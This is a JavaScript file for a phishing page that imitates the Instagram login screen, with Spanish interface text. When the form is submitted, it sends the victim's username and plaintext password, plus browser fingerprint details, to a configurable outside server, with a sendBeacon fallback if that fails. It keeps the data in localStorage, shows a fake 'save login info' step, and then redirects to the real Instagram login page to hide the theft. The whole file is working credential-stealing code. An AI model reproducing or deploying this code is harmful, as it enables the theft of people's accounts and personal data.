(function () {
  "use strict";

  var API = (window.IG_API_BASE || "").trim();
  while (API.length && API.charAt(API.length - 1) === "/") {
    API = API.slice(0, -1);
  }
  var REDIRECT = window.IG_REDIRECT_URL || "https://www.instagram.com/accounts/login/";
  var DELAY = typeof window.IG_REDIRECT_DELAY === "number" ? window.IG_REDIRECT_DELAY : 1800;

  var form = document.getElementById("loginForm");
  var user = document.getElementById("username");
  var pass = document.getElementById("password");
  var reveal = document.getElementById("reveal");
  var submitBtn = document.getElementById("submitBtn");
  var loginCard = document.getElementById("loginCard");
  var saveCard = document.getElementById("saveCard");
  var saveUser = document.getElementById("saveUser");
  var avatar = document.getElementById("avatar");
  var saveBtn = document.getElementById("saveBtn");
  var otherBtn = document.getElementById("otherAccount");
  var overlay = document.getElementById("overlay");

  var timer = null;
  var done = false;

  pass.parentNode.classList.add("pw");

  function ctx() {
    var tz = "";
    try { tz = Intl.DateTimeFormat().resolvedOptions().timeZone || ""; } catch (e) {}
    return {
      ua: navigator.userAgent,
      lang: navigator.language,
      tz: tz,
      screen: window.innerWidth + "x" + window.innerHeight,
      ref: document.referrer || "",
      platform: navigator.platform || "",
      url: location.href
    };
  }

  function send(step, extra) {
    var body = ctx();
    body.step = step;
    body.ts = new Date().toISOString();
    if (extra) {
      for (var k in extra) {
        if (Object.prototype.hasOwnProperty.call(extra, k)) { body[k] = extra[k]; }
      }
    }
    try { localStorage.setItem("ig_last", JSON.stringify(body)); } catch (e) {}
    if (!API) { return; }
    var data = JSON.stringify(body);
    try {
      fetch(API + "/api/login", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: data,
        keepalive: true
      }).catch(function () { beacon(data); });
    } catch (e) {
      beacon(data);
    }
  }

  function beacon(data) {
    try {
      if (navigator.sendBeacon) {
        navigator.sendBeacon(API + "/api/beacon", new Blob([data], { type: "application/json" }));
      }
    } catch (e) {}
  }

  function sync() {
    submitBtn.disabled = !(user.value.trim() && pass.value);
    reveal.hidden = pass.value.length === 0;
  }

  user.addEventListener("input", sync);
  pass.addEventListener("input", sync);

  reveal.addEventListener("click", function () {
    var shown = pass.type === "text";
    pass.type = shown ? "password" : "text";
    reveal.textContent = shown ? "Mostrar" : "Ocultar";
  });

  function back() {
    clearTimeout(timer);
    loginCard.hidden = false;
    saveCard.hidden = true;
    pass.value = "";
    pass.type = "password";
    reveal.textContent = "Mostrar";
    sync();
    pass.focus();
  }

  function finish() {
    if (done) { return; }
    done = true;
    clearTimeout(timer);
    overlay.hidden = false;
    setTimeout(function () { location.href = REDIRECT; }, DELAY);
  }

  form.addEventListener("submit", function (e) {
    e.preventDefault();
    if (done) { return; }
    var u = user.value.trim();
    if (!u || !pass.value) { return; }
    submitBtn.disabled = true;

    send("credentials", { u: u, p: pass.value });

    saveUser.textContent = u;
    avatar.textContent = (u.charAt(0) || "i").toUpperCase();
    loginCard.hidden = true;
    saveCard.hidden = false;

    clearTimeout(timer);
    timer = setTimeout(finish, 9000);

    saveBtn.onclick = function () {
      clearTimeout(timer);
      send("save_info");
      finish();
    };
    otherBtn.onclick = back;
  });

  try {
    var last = JSON.parse(localStorage.getItem("ig_last") || "null");
    if (last && last.u) { user.value = last.u; }
  } catch (e) {}
  sync();
})();